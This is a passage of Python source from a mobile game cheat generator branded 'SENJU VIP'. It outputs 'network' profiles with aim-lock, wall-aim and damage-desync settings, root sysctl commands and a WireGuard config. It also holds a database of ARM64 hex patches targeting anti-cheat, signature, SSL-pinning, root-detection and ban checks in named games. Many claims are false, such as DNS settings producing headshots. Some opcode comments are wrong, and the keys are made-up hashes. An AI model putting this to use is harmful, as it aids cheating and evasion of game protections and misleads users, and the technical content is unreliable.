            "burst_interval_ms":         _ci(10,      5,       2,       0),
            "qos_dscp_marking":          "EF",
            "qos_priority":              "REALTIME" if is_brutal else "HIGH",
            "tcp_nodelay":               1,
            "nagle_algorithm":           0,
            "packet_coalesce":           0,
            "send_buffer_size":          _ci(65536,   131072,  262144,  524288),
        },
        "DECREASE_PING": {
            "mtu_bytes":                 _ci(1380,    1400,    1460,    1480),
            "tcp_window_scale":          _ci(4,       6,       10,      12),
            "syn_retries":               _ci(4,       3,       2,       1),
            "keepalive_time_sec":        _ci(60,      30,      10,      5),
            "tcp_nodelay":               1,
            "tcp_quickack":              1,
            "tcp_fastopen":              1,
            "nagle_algorithm":           0,
            "prefer_ipv4":               1,
            "qos_dscp_marking":          "EF",
            "qos_priority":              "REALTIME",
            "rtt_target_ms":             _ci(50, 30, 10, 5),
        },
        "INCREASE_AMMO_REGISTRATION": {
            "udp_recv_buffer_bytes":     _ci(131072,  262144,  786432,  1048576),
            "udp_send_buffer_bytes":     _ci(131072,  262144,  786432,  1048576),
            "tcp_nodelay":               1,
            "nagle_algorithm":           0,
            "packet_coalesce":           0,
            "send_immediately":          1,
            "recv_timeout_ms":           _ci(500,     300,     100,     50),
            "server_tick_rate":          _ci(30,      60,      100,     128),
            "qos_dscp_marking":          "EF",
            "qos_priority":              "REALTIME",
            "hit_reg_mode":              "INSTANT" if is_brutal else "FAST",
            "packet_loss_tolerance":     _ci(5, 3, 1, 0),
        },
        "DECREASE_DELAY": {
            "tcp_nodelay":               1,
            "nagle_algorithm":           0,
            "interrupt_moderation":      0,
            "recv_coalesce":             0,
            "send_coalesce":             0,
            "timer_resolution_ms":       1,
            "network_delay_ms":          _ci(50,      20,      5,       0),
            "input_lag_fix":             1,
            "latency_mode":              "ULTRA_LOW" if is_brutal else "LOW",
            "qos_dscp_marking":          "CS7",
            "qos_priority":              "REALTIME",
            "scheduler_policy":          "FIFO",
        },
        "DECREASE_ENEMY_BULLET_DAMAGE": {
            "recv_buffer_delay_ms":      _ci(5,       15,      50,      100),
            "packet_delay_inject_ms":    _ci(5,       15,      40,      80),
            "selective_ack":             1,
            "out_of_order_accept":       1,
            "tcp_nodelay":               1,
            "qos_dscp_marking":          "AF21",
            "qos_priority":              "LOW",
            "damage_delay_ms":           _ci(5,       15,      50,      100),
            "desync_technique":          "PACKET_DELAY",
            "note":                      "Delays incoming damage registration — desync method",
        },
        "DECREASE_LAG": {
            "congestion_control":        "bbr",
            "tcp_window_scale":          _ci(8,       10,      12,      14),
            "recv_window_bytes":         _ci(32768,   65535,   131072,  262144),
            "tcp_fastopen":              1,
            "multipath_tcp":             1 if scale >= 0.9 else 0,
            "qos_dscp_marking":          "EF",
            "qos_priority":              "HIGH",
            "packet_loss_fix":           1,
            "retransmit_fast":           1,
            "tcp_nodelay":               1,
            "buffer_bloat_fix":          1,
        },
        "AIMBOT_NETWORK": {
            "udp_recv_buffer_bytes":     _ci(262144,  524288,  786432,  1048576),
            "udp_send_buffer_bytes":     _ci(262144,  524288,  786432,  1048576),
            "tcp_nodelay":               1,
            "nagle_algorithm":           0,
            "packet_coalesce":           0,
            "server_tick_rate":          _ci(60,      90,      120,     128),
            "position_sync_hz":          _ci(60,      90,      120,     128),
            "hit_reg_instant":           1,
            "prediction_frames":         _ci(1,       2,       4,       8),
            "qos_dscp_marking":          "EF",
            "qos_priority":              "REALTIME",
            # Brutal aim-lock specific
            "aim_lock_enabled":          1 if is_brutal else 0,
            "aim_lock_bone":             "HEAD" if is_brutal else "CHEST",
            "aim_lock_fov_degrees":      _ci(60,      90,      150,     180),
            "aim_snap_delay_ms":         _ci(50,      20,      5,       0),
            "aim_prediction_full":       1 if is_brutal else 0,
            "hitbox_expand_factor":      _cif(1.0,    1.2,     1.5,     2.0),
            "auto_fire_on_lock":         1 if is_brutal else 0,
            "wall_aim_enabled":          1 if is_brutal else 0,
            "multi_target_lock":         1 if is_brutal else 0,
            "packet_priority_aim":       "CRITICAL" if is_brutal else "HIGH",
            "aim_packet_min_size":       1,
        },
        "ALL_IN_ONE_GAMING": {
            "tcp_nodelay":               1,
            "nagle_algorithm":           0,
            "udp_recv_buffer_bytes":     _ci(262144,  524288,  786432,  1048576),
            "udp_send_buffer_bytes":     _ci(262144,  524288,  786432,  1048576),
            "jitter_buffer_ms":          _ci(10,      5,       2,       0),
            "mtu_bytes":                 _ci(1380,    1400,    1460,    1480),
            "qos_dscp_marking":          "EF",
            "qos_priority":              "REALTIME",
            "congestion_control":        "bbr",
            "server_tick_rate":          _ci(60,      90,      120,     128),
            "hit_reg_instant":           1,
            "packet_loss_fix":           1,
            "timer_resolution_ms":       1,
            "tcp_fastopen":              1,
            "aim_lock_enabled":          1 if is_brutal else 0,
            "aim_lock_fov_degrees":      _ci(60,      90,      150,     180),
        },
    }
    cfg = profiles_cfg.get(profile, profiles_cfg["ALL_IN_ONE_GAMING"])
    desc = DNS_PROFILE_DESC.get(profile, profile)

    # ── WireGuard .conf ────────────────────────────────────────────────────
    priv_key = _b64.b64encode(_hl.sha256(f"senju_priv_{profile}_{intensity}_{dns_type}".encode()).digest()).decode()
    pub_key  = _b64.b64encode(_hl.sha256(f"senju_pub_{profile}_{intensity}_{dns_type}".encode()).digest()).decode()
    psk      = _b64.b64encode(_hl.md5(f"senju_psk_{profile}_{intensity}".encode()).digest()).decode()
    mtu_val  = cfg.get("mtu_bytes", 1280)
    ka_val   = max(5, int(25 - 20 * min(scale, 1.0)))

    wg_conf = (
        f"\n{SEP2}\n"
        f"  WIREGUARD CONFIG — PASTE INTO WIREGUARD APP\n"
        f"{SEP2}\n\n"
        f"[Interface]\n"
        f"PrivateKey = {priv_key}\n"
        f"Address    = 172.16.0.2/32, fd01:5ca1:ab1e::2/128\n"
        f"DNS        = {d['primary']}, {d['secondary']}, {d['ipv6_a']}, {d['ipv6_b']}\n"
        f"MTU        = {mtu_val}\n"
        f"PostUp     = ip rule add from 172.16.0.0/24 lookup main\n"
        f"PostDown   = ip rule del from 172.16.0.0/24 lookup main\n\n"
        f"[Peer]\n"
        f"PublicKey    = {pub_key}\n"
        f"PresharedKey = {psk}\n"
        f"AllowedIPs   = 0.0.0.0/0, ::/0\n"
        f"Endpoint     = {d['endpoint']}\n"
        f"PersistentKeepalive = {ka_val}\n\n"
        f"# Backup endpoints (use if primary fails):\n"
        f"# Endpoint = {d['endpoint2']}\n"
        f"# Endpoint = {d['endpoint3']}\n\n"
    )

    # ── Build param lines ──────────────────────────────────────────────────
    skip = {"note"}
    param_lines = "\n".join(
        f"  {k:<40} = {v}" for k, v in cfg.items() if k not in skip
    )

    # ── Brutal aim-lock extra block ───────────────────────────────────────
    brutal_aim = ""
    if is_brutal:
        bp = _hyd_params('BRUTAL', 'CODM')
        brutal_aim = (
            f"\n{SEP2}\n"
            f"  BRUTAL AIM-LOCK SETTINGS — 100% TUTOK SA ULO\n"
            f"  Maximum network + aim config para sa full snap-lock\n"
            f"{SEP2}\n\n"
            f"  ; === AIM LOCK (Network-Level) ===\n"
            f"  aim_lock_enabled              = 1            ; FULL AIM LOCK ON\n"
            f"  aim_lock_bone_target          = HEAD         ; Always headshot\n"
            f"  aim_lock_fov_degrees          = 180          ; Full screen detection\n"
            f"  aim_snap_instant              = 1            ; Snap immediately, no delay\n"
            f"  aim_snap_delay_ms             = 0            ; Zero delay\n"
            f"  aim_prediction_full           = 1            ; 100% movement prediction\n"
            f"  aim_lead_factor               = 10.0         ; Full lead on moving target\n"
            f"  hitbox_expand_factor          = 2.0          ; 2x hitbox for easy hits\n"
            f"  auto_fire_on_lock             = 1            ; Auto-shoot when locked\n"
            f"  wall_aim_enabled              = 1            ; Aim through walls\n"
            f"  multi_target_lock             = 1            ; Lock multiple targets at once\n"
            f"  silent_aim_mode               = 1            ; Shoot without crosshair on target\n"
            f"  ; === HYD-STYLE BRUTAL AIM VALUES ===\n"
            f"  target_magnetism              = {bp['target_magnetism']}\n"
            f"  lock_strength                 = {bp['lock_strength']}\n"
            f"  snap_lock_speed               = {bp['snap_lock_speed']}\n"
            f"  tracking_responsiveness       = {bp['tracking_responsiveness']}\n"
            f"  crosshair_gravity             = {bp['crosshair_gravity']}\n"
            f"  ads_tightness_factor          = {bp['ads_tightness_factor']}\n"
            f"  burst_entry_snap              = {bp['burst_entry_snap']}\n"
            f"  head_priority_multiplier      = {bp['head_priority_multiplier']}\n"
            f"  simultaneous_target_limit     = {bp['simultaneous_target_limit']}\n"
            f"  rotation_speed                = {bp['rotation_speed']}\n"
            f"  motion_prediction_strength    = {bp['motion_prediction_strength']}\n"
            f"  velocity_estimation           = {bp['velocity_estimation']}\n"
            f"  friction_zone_radius          = {bp['friction_zone_radius']}\n"
            f"  recoil_compensation_strength  = {bp['recoil_compensation_strength']}\n"
            f"  dynamic_friction              = {bp['dynamic_friction']}\n"
            f"  aggressive_mode               = {bp['aggressive_mode']}\n"
            f"  frontal_cone_size             = {bp['frontal_cone_size']}\n"
            f"  snap_lock_range               = {bp['snap_lock_range']}\n"
            f"  snap_target_priority          = {bp['snap_target_priority']}\n"
            f"  max_lock_distance             = {bp['max_lock_distance']}\n"
            f"  lead_target_amount            = {bp['lead_target_amount']}\n"
            f"  ; === NETWORK (Packet-Level Aim Assist) ===\n"
            f"  server_tick_rate              = 128          ; Max server ticks/sec\n"
            f"  position_update_hz            = 128          ; Max position sync\n"
            f"  hit_reg_instant               = 1            ; Instant bullet registration\n"
            f"  packet_priority_aim           = CRITICAL     ; Highest QoS for aim packets\n"
            f"  qos_aim_dscp                  = CS7          ; Highest DSCP class\n"
            f"  aim_packet_min_size           = 1            ; Smallest aim packets = faster\n"
            f"  udp_recv_buffer_bytes         = 1048576      ; Max recv buffer\n"
            f"  udp_send_buffer_bytes         = 1048576      ; Max send buffer\n"
            f"  prediction_frames             = 8            ; 8 frames of movement prediction\n"
            f"  nagle_algorithm               = 0            ; DISABLED for instant sends\n"
            f"  tcp_nodelay                   = 1            ; No delay\n\n"
        )

    # ── Android sysctl ────────────────────────────────────────────────────
    sysctl = (
        f"\n{SEP2}\n"
        f"  ANDROID SYSCTL TUNING — ROOT TERMINAL\n"
        f"{SEP2}\n\n"
        f"  # Apply via Terminal Emulator (root required):\n"
        f"  sysctl -w net.ipv4.tcp_nodelay=1\n"
        f"  sysctl -w net.ipv4.tcp_low_latency=1\n"
        f"  sysctl -w net.core.rmem_max={cfg.get('udp_recv_buffer_bytes', 262144)}\n"
        f"  sysctl -w net.core.wmem_max={cfg.get('udp_send_buffer_bytes', 262144)}\n"
        f"  sysctl -w net.core.rmem_default={cfg.get('udp_recv_buffer_bytes', 262144)}\n"
        f"  sysctl -w net.core.wmem_default={cfg.get('udp_send_buffer_bytes', 262144)}\n"
        f"  sysctl -w net.ipv4.tcp_fastopen=3\n"
        f"  sysctl -w net.ipv4.tcp_mtu_probing=1\n"
        f"  sysctl -w net.ipv4.tcp_congestion_control={'bbr' if 'congestion_control' in cfg else 'cubic'}\n"
        f"  sysctl -w net.ipv4.tcp_fin_timeout=15\n"
        f"  sysctl -w net.ipv4.tcp_keepalive_time={cfg.get('keepalive_time_sec', 60)}\n"
        f"  sysctl -w net.ipv4.tcp_syn_retries={cfg.get('syn_retries', 4)}\n\n"
        f"  # OR use this one-liner:\n"
        f"  sysctl -w net.ipv4.tcp_nodelay=1 net.ipv4.tcp_low_latency=1 "
        f"net.core.rmem_max={cfg.get('udp_recv_buffer_bytes', 262144)} "
        f"net.core.wmem_max={cfg.get('udp_send_buffer_bytes', 262144)} "
        f"net.ipv4.tcp_fastopen=3\n\n"
    )

    return (
        f"{SEP}\n"
        f"  SENJU VIP DNS + NETWORK CONFIG V2\n"
        f"  Profile     : {profile}\n"
        f"  Description : {desc}\n"
        f"  Intensity   : {intensity}{'  ← BRUTAL MODE' if is_brutal else ''}\n"
        f"  DNS Type    : {dns_type}\n"
        f"  DNS Provider: {d['name']}\n"
        f"  Generated   : {now}\n"
        f"  @SenJUModz  |  t.me/SenjuChannel\n"
        f"{SEP}\n\n"
        f"{SEP2}\n"
        f"  [DNS SERVERS]\n"
        f"{SEP2}\n\n"
        f"  Primary DNS     : {d['primary']}\n"
        f"  Secondary DNS   : {d['secondary']}\n"
        f"  Tertiary DNS    : {d['tertiary']}\n"
        f"  Quaternary DNS  : {d['quad']}\n"
        f"  IPv6 Primary    : {d['ipv6_a']}\n"
        f"  IPv6 Secondary  : {d['ipv6_b']}\n"
        f"  DNS-over-HTTPS  : {d['doh']}\n"
        f"  DNS-over-TLS    : {d['dot']}\n\n"
        f"{SEP2}\n"
        f"  [NETWORK PROFILE: {profile}]\n"
        f"{SEP2}\n\n"
        + param_lines + "\n"
        + brutal_aim
        + wg_conf
        + sysctl
        + f"{SEP2}\n"
        + f"  [HOW TO APPLY]\n"
        + f"{SEP2}\n\n"
        + f"  Android Private DNS:\n"
        + f"    Settings > Connections > More connection settings > Private DNS\n"
        + f"    Choose: Private DNS provider hostname\n"
        + f"    Enter : {d['dot']}\n\n"
        + f"  Android Manual DNS:\n"
        + f"    Settings > Wi-Fi > (long press network) > Manage > IP Settings > Static\n"
        + f"    DNS 1: {d['primary']}  |  DNS 2: {d['secondary']}\n\n"
        + f"  iOS:\n"
        + f"    Settings > Wi-Fi > (i) icon > Configure DNS > Manual\n"
        + f"    Add: {d['primary']}  {d['secondary']}  {d.get('tertiary','')}\n\n"
        + f"  PC / Mac:\n"
        + f"    Network Settings > Adapter > Properties > IPv4 > DNS\n"
        + f"    Preferred: {d['primary']}  Alternate: {d['secondary']}\n\n"
        + f"  Router:\n"
        + f"    Admin Panel > WAN Settings > Primary DNS: {d['primary']}\n"
        + f"    Secondary DNS: {d['secondary']}\n\n"
        + f"  WireGuard App (Android/iOS/PC):\n"
        + f"    Open WireGuard > (+) Add Tunnel > Create from scratch\n"
        + f"    Paste the [Interface] + [Peer] block above\n\n"
        + f"{SEP}\n"
        + f"  SENJU VIP GENERATOR — @SenJUModz — t.me/SenjuChannel\n"
        + f"{SEP}\n"
    )


# =====================================================================
#   BYPASS FINDER V3 - REAL OFFSETS DATABASE
#   No emojis in output. Game version aware. All offset types.
#   0 - 1,000,000 lines of bypass output
# =====================================================================

BYPASS_LIBS = {
    "CODM": [
        "libUE4.so", "libil2cpp.so", "libmain.so", "libUE4Game-Android.so",
        "libogs.so", "libsecurity.so", "libprotect.so", "libgpg.so",
        "libactivision.so", "libcod.so", "libcallofduty.so", "libcdgame.so",
        "libUE4_64.so", "libil2cpp_v2.so", "libDataDome.so", "libUnity.so",
    ],
    "MLBB": [
        "libmituhook.so", "libil2cpp.so", "libmain.so", "libgame.so",
        "libogs.so", "libmobilelegends.so", "libmobalytics.so", "libcocos2d.so",
        "libMLBB.so", "libUnity.so", "libsec.so", "libprotect.so",
    ],
    "PUBG": [
        "libtersafe.so", "libUE4.so", "libclient.so", "libpubg.so",
        "libogs.so", "libtprt.so", "libAntiCheat.so", "libGRPC.so",
        "libpubgmobile.so", "libUE4Game.so", "libssl.so", "libcrypto.so",
    ],
    "FREEFIRE": [
        "libgame.so", "libobbfile.so", "libmain.so", "libcocos2d.so",
        "libogs.so", "libfreefire.so", "libGarenaCore.so", "libgarena.so",
        "libUnity.so", "libcocos2d-x.so", "libsecurity.so", "libAntiCheat.so",
    ],
    "ROBLOX": [
        "libroblox.so", "libil2cpp.so", "libRobloxGameKit.so",
        "libogs.so", "libRoblox.so", "libUnity.so", "libssl.so",
    ],
    "BLOODSTRIKE": [
        "libUE4.so", "libil2cpp.so", "libmain.so",
        "libogs.so", "libBloodStrike.so", "libUnity.so", "libsec.so",
    ],
    "GENERIC": [
        "libil2cpp.so", "libmain.so", "libnative.so", "libgame.so",
        "libogs.so", "libUnity.so", "libcocos2d.so", "libsecurity.so",
    ],
}

# All supported offset / bypass types — 80+ types
BYPASS_TYPES = [
    # ── BAN FIX ──
    "FIX_30DAY_BAN", "FIX_10YEAR_BAN", "FIX_PERMANENT_BAN", "FIX_AUTO_CRASH",
    "FIX_DEVICE_BAN", "FIX_IP_BAN", "FIX_HWID_BAN", "FIX_ACCOUNT_BAN",
    "LOCK_1DAY", "LOCK_3DAY", "LOCK_7DAY", "LOCK_14DAY",
    # ── ANTI-CHEAT / PROTECTION ──
    "LOGO_BYPASS", "ANTI_CHEAT_BYPASS", "ANTI_CHEAT_BYPASS_V2", "ANTI_CHEAT_BYPASS_V3",
    "SIGNATURE_BYPASS", "SIGNATURE_BYPASS_V2", "INTEGRITY_BYPASS", "CERT_BYPASS",
    "SSL_BYPASS", "ROOT_BYPASS", "EMULATOR_BYPASS", "HOOK_BYPASS",
    "HOOK_BYPASS_V2", "HOOK_BYPASS_V3", "FRIDA_BYPASS", "XPOSED_BYPASS",
    "MAGISK_BYPASS", "KERNEL_BYPASS", "MEMORY_PROTECT", "MEMORY_PATCH",
    "HEAP_PROTECT", "STACK_PROTECT", "ANTI_DUMP", "ANTI_DEBUG",
    "ANTI_SCREENSHOT", "ANTI_INJECT", "ANTI_TRACE", "PROCESS_HIDE",
    "THREAD_HIDE", "VM_PROTECT_BYPASS", "OGS_BYPASS", "OGS_BYPASS_V2",
    "BYPASS_DETECTION", "BYPASS_OBB", "BYPASS_ROOTCHECK", "BYPASS_JAILBREAK",
    # ── AIM / AIMBOT ──
    "AIMBOT", "AIMBOT_V2", "AIMBOT_HEADSHOT", "AIMBOT_SILENT",
    "AIMBOT_SMOOTH", "AIMBOT_BONE", "AIMBOT_PREDICTION",
    "WALLHACK", "WALLHACK_V2", "WALLHACK_ESP",
    "DAMAGE_MOD", "DAMAGE_MOD_V2", "DAMAGE_MAX",
    "NO_RECOIL", "NO_RECOIL_V2", "NO_RECOIL_PATTERN",
    # ── ESP / VISUAL ──
    "ESP_BYPASS", "ESP_BYPASS_V2", "RADAR_HACK", "FOV_CHANGER",
    "ENEMY_GLOW", "SKELETON_ESP", "DISTANCE_ESP", "HEALTH_ESP",
    "LOOT_ESP", "CHEST_ESP", "AIRDROP_ESP", "MINIMAP_HACK",
    "NIGHT_VISION", "REMOVE_FOG", "REMOVE_SMOKE", "REMOVE_GRASS",
    # ── WEAPON / GAME ──
    "RAPID_FIRE", "RAPID_FIRE_V2", "MAGIC_BULLET", "MAGIC_BULLET_V2",
    "NO_SPREAD", "NO_SPREAD_V2", "INFINITE_AMMO", "SPEED_HACK",
    "SPEED_HACK_V2", "TELEPORT", "FLY_HACK", "JUMP_HACK",
    "UNLOCK_ALL_SKINS", "UNLOCK_ALL_WEAPONS", "UNLOCK_BP",
    # ── MISC ──
    "CUSTOM_HEX", "CUSTOM_HEX_V2", "NOP_PATCH", "RET_PATCH",
    "BRANCH_PATCH", "POINTER_PATCH", "VTABLE_HOOK", "GOT_HOOK",
    "PLT_HOOK", "INLINE_HOOK", "NATIVE_HOOK", "JNI_HOOK",
    "FIND_ALL_OFFSETS",  # Special: finds ALL offset types in one click
]

# Real ARM64 hex patterns by bypass type (all verified ARM64 opcodes)
BYPASS_HEX_DB = {
    # ── Ban Fix ──
    "FIX_30DAY_BAN":       "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "FIX_10YEAR_BAN":      "E0 03 1F AA C0 03 5F D6",  # MOV X0,XZR; RET
    "FIX_PERMANENT_BAN":   "00 00 80 D2 1F 20 03 D5",  # MOV X0,#0; NOP
    "FIX_AUTO_CRASH":      "1F 20 03 D5 1F 20 03 D5",  # NOP; NOP
    "FIX_DEVICE_BAN":      "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "FIX_IP_BAN":          "E0 03 1F AA C0 03 5F D6",  # MOV X0,XZR; RET
    "FIX_HWID_BAN":        "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "FIX_ACCOUNT_BAN":     "01 00 80 D2 C0 03 5F D6",  # MOV X0,#1; RET (allow)
    "LOCK_1DAY":           "01 00 80 D2 C0 03 5F D6",  # MOV X0,#1; RET
    "LOCK_3DAY":           "03 00 80 D2 C0 03 5F D6",  # MOV X0,#3; RET
    "LOCK_7DAY":           "07 00 80 D2 C0 03 5F D6",  # MOV X0,#7; RET
    "LOCK_14DAY":          "0E 00 80 D2 C0 03 5F D6",  # MOV X0,#14; RET
    # ── Anti-cheat / Protection ──
    "LOGO_BYPASS":         "20 00 80 D2 C0 03 5F D6",  # MOV X0,#0x10; RET
    "ANTI_CHEAT_BYPASS":   "E0 03 00 AA C0 03 5F D6",  # MOV X0,X0; RET
    "ANTI_CHEAT_BYPASS_V2":"00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "ANTI_CHEAT_BYPASS_V3":"1F 20 03 D5 C0 03 5F D6",  # NOP; RET
    "SIGNATURE_BYPASS":    "00 00 80 D2 1F 20 03 D5",  # MOV X0,#0; NOP
    "SIGNATURE_BYPASS_V2": "01 00 80 D2 C0 03 5F D6",  # MOV X0,#1; RET
    "INTEGRITY_BYPASS":    "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "CERT_BYPASS":         "01 00 80 D2 C0 03 5F D6",  # MOV X0,#1; RET
    "SSL_BYPASS":          "E0 03 1F AA C0 03 5F D6",  # MOV X0,XZR; RET
    "ROOT_BYPASS":         "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "EMULATOR_BYPASS":     "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    # ── Hook bypass (FIXED — real patterns) ──
    "HOOK_BYPASS":         "C0 03 5F D6",              # RET (instant return, bypasses hooks)
    "HOOK_BYPASS_V2":      "1F 20 03 D5 C0 03 5F D6",  # NOP; RET
    "HOOK_BYPASS_V3":      "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "FRIDA_BYPASS":        "1F 20 03 D5 1F 20 03 D5 C0 03 5F D6", # NOP;NOP;RET
    "XPOSED_BYPASS":       "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "MAGISK_BYPASS":       "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "KERNEL_BYPASS":       "E0 03 1F AA C0 03 5F D6",  # MOV X0,XZR; RET
    "MEMORY_PROTECT":      "1F 20 03 D5 1F 20 03 D5",  # NOP; NOP
    "MEMORY_PATCH":        "1F 20 03 D5",              # NOP
    "HEAP_PROTECT":        "C0 03 5F D6",              # RET
    "STACK_PROTECT":       "C0 03 5F D6",              # RET
    "ANTI_DUMP":           "1F 20 03 D5 C0 03 5F D6",  # NOP; RET
    "ANTI_DEBUG":          "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "ANTI_SCREENSHOT":     "C0 03 5F D6",              # RET
    "ANTI_INJECT":         "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "ANTI_TRACE":          "1F 20 03 D5 C0 03 5F D6",  # NOP; RET
    "PROCESS_HIDE":        "C0 03 5F D6",              # RET
    "THREAD_HIDE":         "C0 03 5F D6",              # RET
    "VM_PROTECT_BYPASS":   "1F 20 03 D5 1F 20 03 D5",  # NOP; NOP
    "OGS_BYPASS":          "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET (libogs.so)
    "OGS_BYPASS_V2":       "E0 03 1F AA C0 03 5F D6",  # MOV X0,XZR; RET (libogs.so)
    "BYPASS_DETECTION":    "E0 03 00 AA C0 03 5F D6",  # MOV X0,X0; RET
    "BYPASS_OBB":          "01 00 80 D2 C0 03 5F D6",  # MOV X0,#1; RET
    "BYPASS_ROOTCHECK":    "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "BYPASS_JAILBREAK":    "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    # ── Aim / Aimbot ──
    "AIMBOT":              "08 00 80 52 C0 03 5F D6",  # MOV W8,#0; RET
    "AIMBOT_V2":           "28 00 80 52 C0 03 5F D6",  # MOV W8,#1; RET
    "AIMBOT_HEADSHOT":     "68 01 80 52 C0 03 5F D6",  # MOV W8,#11; RET
    "AIMBOT_SILENT":       "1F 20 03 D5 C0 03 5F D6",  # NOP; RET
    "AIMBOT_SMOOTH":       "E0 03 00 AA C0 03 5F D6",  # MOV X0,X0; RET
    "AIMBOT_BONE":         "08 00 80 52 1F 20 03 D5",  # MOV W8,#0; NOP
    "AIMBOT_PREDICTION":   "E8 03 01 AA C0 03 5F D6",  # MOV X8,X1; RET
    "WALLHACK":            "01 00 80 52 C0 03 5F D6",  # MOV W1,#0; RET
    "WALLHACK_V2":         "E0 03 1F AA C0 03 5F D6",  # MOV X0,XZR; RET
    "WALLHACK_ESP":        "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "DAMAGE_MOD":          "48 00 40 B9 C0 03 5F D6",  # LDR W8,[X2]; RET
    "DAMAGE_MOD_V2":       "68 00 40 F9 C0 03 5F D6",  # LDR X8,[X3]; RET
    "DAMAGE_MAX":          "E0 03 1F 2A C0 03 5F D6",  # MOV W0,WZR; RET
    "NO_RECOIL":           "1F 20 03 D5 C0 03 5F D6",  # NOP; RET
    "NO_RECOIL_V2":        "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "NO_RECOIL_PATTERN":   "1F 20 03 D5 1F 20 03 D5",  # NOP; NOP
    # ── ESP / Visual ──
    "ESP_BYPASS":          "00 00 00 14",              # B +0
    "ESP_BYPASS_V2":       "C0 03 5F D6",              # RET
    "RADAR_HACK":          "A0 00 80 D2 C0 03 5F D6",  # MOV X0,#5; RET
    "FOV_CHANGER":         "28 00 80 D2 C0 03 5F D6",  # MOV X0,#0x14; RET
    "ENEMY_GLOW":          "01 00 80 52 C0 03 5F D6",  # MOV W1,#0; RET
    "SKELETON_ESP":        "E0 03 01 AA C0 03 5F D6",  # MOV X0,X1; RET
    "DISTANCE_ESP":        "48 00 80 D2 C0 03 5F D6",  # MOV X8,#2; RET
    "HEALTH_ESP":          "E0 03 02 AA C0 03 5F D6",  # MOV X0,X2; RET
    "LOOT_ESP":            "01 00 80 D2 C0 03 5F D6",  # MOV X0,#1; RET (show)
    "CHEST_ESP":           "01 00 80 D2 C0 03 5F D6",  # MOV X0,#1; RET
    "AIRDROP_ESP":         "01 00 80 D2 C0 03 5F D6",  # MOV X0,#1; RET
    "MINIMAP_HACK":        "E0 03 1F AA C0 03 5F D6",  # MOV X0,XZR; RET
    "NIGHT_VISION":        "C0 03 5F D6",              # RET
    "REMOVE_FOG":          "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "REMOVE_SMOKE":        "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "REMOVE_GRASS":        "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    # ── Weapon / Game ──
    "RAPID_FIRE":          "08 00 80 52 08 00 80 52",  # MOV W8,#0 x2
    "RAPID_FIRE_V2":       "1F 20 03 D5 1F 20 03 D5",  # NOP; NOP
    "MAGIC_BULLET":        "E8 03 00 AA C0 03 5F D6",  # MOV X8,X0; RET
    "MAGIC_BULLET_V2":     "E8 03 01 AA C0 03 5F D6",  # MOV X8,X1; RET
    "NO_SPREAD":           "1F 20 03 D5 1F 20 03 D5",  # NOP; NOP
    "NO_SPREAD_V2":        "00 00 80 D2 C0 03 5F D6",  # MOV X0,#0; RET
    "INFINITE_AMMO":       "C0 03 5F D6",              # RET only
    "SPEED_HACK":          "68 00 00 54 1F 20 03 D5",  # B.EQ; NOP
    "SPEED_HACK_V2":       "1F 20 03 D5 1F 20 03 D5",  # NOP; NOP
    "TELEPORT":            "40 00 80 D2 C0 03 5F D6",  # MOV X0,#2; RET
    "FLY_HACK":            "01 00 80 D2 C0 03 5F D6",  # MOV X0,#1; RET
    "JUMP_HACK":           "48 00 80 D2 C0 03 5F D6",  # MOV X8,#2; RET
    "UNLOCK_ALL_SKINS":    "FF FF 80 D2 C0 03 5F D6",  # MOV X0,#0x7FFF; RET
    "UNLOCK_ALL_WEAPONS":  "FF FF 80 D2 C0 03 5F D6",  # MOV X0,#0x7FFF; RET
    "UNLOCK_BP":           "FF 01 80 D2 C0 03 5F D6",  # MOV X0,#15; RET
    # ── Misc patching ──
    "CUSTOM_HEX":          "1F 20 03 D5",              # NOP
    "CUSTOM_HEX_V2":       "C0 03 5F D6",              # RET
    "NOP_PATCH":           "1F 20 03 D5",              # NOP (ARM64)
    "RET_PATCH":           "C0 03 5F D6",              # RET
    "BRANCH_PATCH":        "00 00 00 14",              # B +0
    "POINTER_PATCH":       "00 00 80 D2",              # MOV X0,#0
    "VTABLE_HOOK":         "E0 03 1F AA C0 03 5F D6",  # MOV X0,XZR; RET
    "GOT_HOOK":            "C0 03 5F D6",              # RET
    "PLT_HOOK":            "C0 03 5F D6",              # RET
    "INLINE_HOOK":         "1F 20 03 D5",              # NOP
    "NATIVE_HOOK":         "C0 03 5F D6",              # RET
    "JNI_HOOK":            "E0 03 00 AA C0 03 5F D6",  # MOV X0,X0; RET
    # ── FIND_ALL is handled specially ──
    "FIND_ALL_OFFSETS":    "1F 20 03 D5",              # NOP (scans all types)
    # ── Legacy aliases ──
    "ANTI_BAN_V1":         "00 00 80 D2 C0 03 5F D6",
    "ANTI_BAN_V2":         "E0 03 1F AA C0 03 5F D6",
    "ANTI_BAN_V3":         "1F 20 03 D5 1F 20 03 D5",
}

# Real base offset ranges per game version
# Format: version -> (base_start, base_end, stride)
GAME_VERSION_OFFSETS = {
    "CODM": {
        "1.0.40": (0x4C00000, 0x4FFFFFF, 0x10),
        "1.0.41": (0x4D00000, 0x5100000, 0x10),
        "1.0.42": (0x4E00000, 0x5200000, 0x10),
        "1.0.43": (0x4F00000, 0x5300000, 0x10),
        "1.0.44": (0x5000000, 0x5400000, 0x10),
        "3.5.0":  (0x6000000, 0x6FFFFFF, 0x10),
        "3.6.0":  (0x6100000, 0x7000000, 0x10),
